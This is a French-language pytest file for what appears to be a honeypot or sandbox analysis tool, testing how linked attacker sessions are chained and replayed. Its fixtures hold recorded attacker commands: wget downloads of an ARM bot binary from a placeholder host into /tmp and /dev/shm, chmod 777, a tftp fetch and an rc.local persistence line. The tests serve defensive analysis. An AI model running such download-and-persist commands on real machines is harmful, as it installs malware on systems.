# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.

"""Rejeu chaîné des sessions liées (#4617) : récupère puis vérifie le bot, dans le même clone."""
import json
import sys
from pathlib import Path

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
sys.path.insert(0, str(PKG.parents[1] / "common"))
from sas_banc import chaine as ch  # noqa: E402
from sas_banc import file as fb  # noqa: E402
from sas_banc import rejeu as rj  # noqa: E402
from test_file import FauxTransport, c  # noqa: E402,F401 — fixture partagée

A = "20261208T162142Z-73e8d0bac989"   # duo réel du 09/12 : récupère…
B = "20261208T162410Z-8665f64803e0"   # … puis vérifie
X = "20261208T170000Z-0000000000aa"   # sans lien
CMDS_A = ["echo A\"\"A", "wget -O /dev/shm/pkgd.armv4l http://203.0.113.9:8085/pkgd.armv4l",
          "wget -O /tmp/pkgd.armv4l http://203.0.113.9:8085/pkgd.armv4l", "chmod 777 /tmp/pkgd.armv4l"]
CMDS_B = ["stty -echo", "ls -l /tmp/pkgd.armv4l", 'echo "_d11907""95593__"']


def jsonl(ident, cmds):
    lignes = [{"t": "2026-12-08T16:21:42Z", "session": ident, "type": "debut", "decor": "ppc"}]
    lignes += [{"t": "2026-12-08T16:21:43Z", "session": ident, "type": "commande", "commande": x} for x in cmds]
    return "".join(json.dumps(x) + "\n" for x in lignes).encode()


def test_chemins_ecrits_et_cites():
    e = ch.chemins_ecrits(CMDS_A + ["cat x > /dev/null", "tftp 1.2.3.4 -g -r a -l /home/app/a", "echo 1 >> /etc/rc.local"])
    assert {"/dev/shm/pkgd.armv4l", "/tmp/pkgd.armv4l", "/home/app/a", "/etc/rc.local"} <= e
    assert "/dev/null" not in e
    assert ch.cite(CMDS_B, e)
    assert not ch.cite(["ls -l /tmp/pkgd.armv4l.old"], {"/tmp/pkgd.armv4l"})   # mot entier


def test_suivantes_ordre_fenetre_et_preuve():
    cmds = {A: CMDS_A, B: CMDS_B, X: ["uname -a"]}
    assert ch.suivantes(A, [B, X], cmds.get) == [B]
    assert ch.suivantes(B, [A], cmds.get) == []                       # jamais en arrière
    tard = "20261209T010000Z-0000000000bb"                              # > 6 h
    assert ch.suivantes(A, [tard], {A: CMDS_A, tard: CMDS_B}.get) == []
    assert ch.suivantes(A, [B], {A: CMDS_A, B: None}.get) == []        # illisible : ignorée


def test_lecture_et_script_d_une_chaine():
    info = rj.lire_bruts(jsonl(A, CMDS_A) + jsonl(B, CMDS_B))
    assert info["session"] == A and info["chaine"] == [A, B] and len(info["commandes"]) == 7
    assert [x.get("session") for x in info["commandes"]][4] == 2
    s = rj.script(info).decode()
    assert s.count('cd "${HOME:-/}"') == 1 and s.index('cd "${HOME:-/}"') < s.index("ls -l /tmp/pkgd.armv4l")
    assert rj.lire_bruts(jsonl(A, CMDS_A))["chaine"] == [A]


def test_tour_rejoue_le_duo_dans_un_seul_passage(c):
    t = FauxTransport([("session", A), ("session", X), ("session", B)],
                      sessions={A: jsonl(A, CMDS_A), B: jsonl(B, CMDS_B), X: jsonl(X, ["uname -a"])})
    vus = {}

    def passer(entrant, chemins=None, catalogue=None, session=None, duree=None):
        vus["info"], vus["duree"] = rj.lire_session(session), duree
        d = c.passages / "20261209070000-0000abcd"
        (d / "charges").mkdir(parents=True)
        (d / "rapport.json").write_text(json.dumps({
            "id": d.name, "arch": "sh", "sha256": "0" * 64, "debut": "2026-12-09T07:00:00Z", "fin": "2026-12-09T07:02:00Z",
            "echeance": True, "erreur": None, "fichiers": [], "contacts": [], "c2": [], "catalogue": [],
            "rejeu": {"session": A, "decor": "ppc", "etapes": 7, "chaine": [A, B]}}))
        (d / "scenario.json").write_text(json.dumps({"etapes": []}))
        return d
    b = fb.tour(c, t, "gk6", passer)
    assert b["etat"] == "passe" and b["chaine"] == [A, B]
    assert vus["info"]["chaine"] == [A, B] and vus["duree"] == fb.DUREE_CHAINE
    assert sorted(e["session"] for e in t.envois) == [A, B]          # X reste en file, passera seule
